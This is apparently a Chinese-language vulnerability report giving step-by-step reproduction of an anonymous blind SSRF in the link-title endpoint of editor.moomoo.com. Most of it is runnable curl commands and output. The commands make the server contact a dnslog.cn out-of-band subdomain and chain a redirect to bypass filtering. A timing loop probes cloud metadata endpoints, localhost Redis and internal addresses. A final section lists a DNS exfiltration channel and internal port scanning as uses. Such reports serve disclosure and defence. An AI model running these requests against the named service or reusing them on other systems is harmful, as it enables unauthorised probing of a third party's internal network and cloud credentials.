# editor.moomoo.com /link-title 匿名 Blind SSRF

## 前置条件
- 接口匿名可用，无需任何 Cookie / 登录态。
- 需要一个能观测 DNS 记录的 OOB 平台（dnslog.cn / interactsh / 自建 DNSLog）。
  dnslog.cn 的 getdomain.php 与 getrecords.php 必须共享同一个 Cookie jar（PHPSESSID）。
- curl 必须 `--noproxy '*'` 直连：本机代理会污染耗时与 OOB 结论。
- 每次测试用**唯一**子域（随机串），否则同 zone 的旧记录会让结论不可信。

## 接口
```
GET https://editor.moomoo.com/link-title?url=<URL-encoded 目标>
```
- 抓取成功（目标返回可解析 HTML）：
```
HTTP/1.1 200
{"code":0,"linkTitle":"Moomoo: Online Trading Platform, Commission-Free Stock Trading"}
```
- 抓不到 `<title>`（无 HTML / 超时 / 非 200 / 不可达）：一律
```
HTTP/1.1 200
{"code":-19,"message":"crawl title failed"}
```
> 关键：`code=-19` **不等于**被拦截。内网地址、死端口、无 title 的页面都返回 -19。

## 复现步骤

### 1) 正常性基线
```bash
curl -sS --noproxy '*' -m 15 \
  -A '<任意正常浏览器 UA>' \
  'https://editor.moomoo.com/link-title?url=https%3A%2F%2Fwww.moomoo.com%2F'
```
期望 `code=0` 并回显目标页 title —— 证明请求由服务端发出，而非客户端重定向。

### 2) 取唯一 OOB 子域
```bash
curl -sS -c jar.txt 'http://www.dnslog.cn/getdomain.php'    # => t218uz.dnslog.cn
curl -sS -b jar.txt -c jar.txt 'http://www.dnslog.cn/getdomain.php'
```

### 3) 把 OOB 子域作为抓取目标提交
```bash
curl -sS --noproxy '*' \
  'https://editor.moomoo.com/link-title?url=http%3A%2F%2Fsub34662.t218uz.dnslog.cn%2F'
# => {"code":-19,"message":"crawl title failed"}   ← 预期失败（OOB 站无 title）
```

### 4) 查 OOB 记录 —— 判据在这里
```bash
curl -sS -b jar.txt 'http://www.dnslog.cn/getrecords.php'
```
实测返回：
```json
[["sub34662.t218uz.dnslog.cn","49.51.82.247","2026-11-05 03:24:00"],
 ["sub34662.t218uz.dnslog.cn","49.51.82.247","2026-11-05 03:24:00"],
 ["t218uz.dnslog.cn","49.51.82.43","2026-11-05 03:23:57"],
 ["t218uz.dnslog.cn","49.51.82.247","2026-11-05 03:23:57"]]
```
唯一子域出现 A 记录 → 目标服务端确实解析了任意主机名，**SSRF 成立**。
（本次测试机 DNS 被劫持到 198.18.2.x，不可能产生该记录，可排除客户端侧污染。）

### 5) 302 重定向跟随验证
```bash
curl -sS --noproxy '*' \
 'https://editor.moomoo.com/link-title?url=https%3A%2F%2Fpostman-echo.com%2Fredirect-to%3Furl%3Dhttp%253A%252F%252Fdnslog124.t218uz.dnslog.cn%252F'
# => 200 (1.04s) {"code":-19}
curl -sS -b jar.txt 'http://www.dnslog.cn/getrecords.php'
# => 新增 ["dnslog124.t218uz.dnslog.cn","49.51.82.43","2026-11-05 03:24:55"]
#    ["dnslog124.t218uz.dnslog.cn","49.51.82.247","2026-11-05 03:24:55"]
```
重定向后的新地址同样被请求 → 白名单/地址过滤在跳转后依然不生效。
旁证：`http://github.com`（301→https）与 `is.gd→moomoo` 均回显最终页 title。

### 6) 内网 / 云元数据地址对照（看耗时，不看响应体）
```bash
for u in 'http://169.254.169.254/latest/meta-data/' \
         'http://100.100.100.200/latest/meta-data/' \
         'http://metadata.tencentyun.com/latest/meta-data/' \
         'http://127.0.0.1:6379/' 'http://10.0.0.1:80/' \
         'http://1.1.1.1:81/' ; do   # 最后一个 = 公网死端口基线
  enc=$(python -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$u")
  printf '%-48s ' "$u"
  curl -sS --noproxy '*' -o /dev/null -w '%{time_total}s\n' \
    "https://editor.moomoo.com/link-title?url=$enc"
done
```
实测：
| 目标 | 响应 | 耗时 |
|---|---|---|
| 169.254.169.254/latest/meta-data/ | -19 | 3.30s |
| 100.100.100.200/latest/meta-data/ | -19 | 3.37s |
| metadata.tencentyun.com/latest/meta-data/ | -19 | 5.15s |
| 1.1.1.1:81（死端口基线） | -19 | 3.25s |
| https://www.moomoo.com（正常站点） | code=0 | <1s |

内网地址耗时与"公网不可达端口"同档，且响应**不是** CDN EdgeOne 566 挑战页、也不是网关 439 参数错误 → 输入层未过滤，服务端确实发起了 TCP 连接。

## 判据汇总
- ✅ 成立：OOB 出现**自己随机生成的唯一子域**解析记录。
- ✅ 成立：302 后出现第二个子域记录 → 重定向同样不受限。
- ✅ 成立：内网地址耗时 ≈ 死端口基线，且无 WAF/网关特征响应。
- ⚠️ blind：无 OOB 记录时，单凭 `code=-19` **不能**判定"被拦截"或"可达"。

## 失败常见原因
1. 忘加 `--noproxy '*'` → 本地代理接管，耗时与解析全失真。
2. `getdomain.php` / `getrecords.php` 未共享 Cookie jar → 查不到记录。
3. 复用同一子域多做测试 → 分不清新请求与历史记录。
4. 把 `code=-19` 当成拦截证据 → 内网地址同样返回 -19。
5. 期望从内网直接读数据 → 本接口只回显 `<title>`，无 HTML 的内网服务天然读不到（blind）。

## 可利用面
- DNS 外带通道（配合带 URL 的回连载荷做数据外带）。
- 内网存活/端口探测侧信道：可达 HTTP 端口解析到 title 时 <1s 且 `code=0`；不可达端口统一 -19 + 3s 档超时。
- 当前网络环境下 127.0.0.1 全端口与内网目标均未取得可读 HTML，未造成数据泄露。